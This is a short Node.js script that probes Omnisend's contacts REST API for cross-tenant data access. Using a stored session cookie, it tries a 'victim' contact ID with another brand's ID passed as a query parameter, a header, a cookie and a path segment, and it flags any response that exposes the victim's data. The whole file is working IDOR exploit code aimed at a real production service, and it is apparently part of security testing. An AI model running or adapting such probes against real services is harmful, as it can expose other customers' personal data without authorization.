const fs = require('fs');
const CT = '6b3583155be0453d44e2cb2b';
const V = '6b357f7fe0e24c98ccb52033';
const VA = '6b357f7ff5c95a3d04b78c59';
const C1 = fs.readFileSync('cookie1.txt', 'utf8');

const cases = [
  ['ids + brandId',      `/REST/contacts/v2/contacts?ids=${CT}&brandId=${V}`, {}],
  ['ids + brandID',      `/REST/contacts/v2/contacts?ids=${CT}&brandID=${V}`, {}],
  ['ids + accountId',    `/REST/contacts/v2/contacts?ids=${CT}&accountId=${VA}`, {}],
  ['ids + header',       `/REST/contacts/v2/contacts?ids=${CT}`, { 'x-brand-id': V }],
  ['ids + cookie',       `/REST/contacts/v2/contacts?ids=${CT}`, { cookie: `${C1}; gtm_brandID=${V}` }],
  ['search global',      `/REST/contacts/v2/contacts?search=victim-probe`, {}],
  ['path brand list',    `/REST/contacts/v2/brands/${V}/contacts`, {}],
  ['path brand + ids',   `/REST/contacts/v2/brands/${V}/contacts?ids=${CT}`, {}],
  ['accounts path brand',`/REST/contacts/v1/brands/${V}/contacts?ids=${CT}`, {}],
];

(async () => {
  for (const [label, path, extra] of cases) {
    const r = await fetch('https://app.omnisend.com' + path, {
      headers: { accept: 'application/json', ...extra, cookie: extra.cookie || C1 },
    });
    const t = (await r.text()).replace(/\s+/g, ' ');
    const leak = t.includes('victim-probe');
    console.log(`${r.status} ${leak ? 'LEAK' : '    '} ${label}  -> ${t.slice(0, 100)}`);
  }
})();
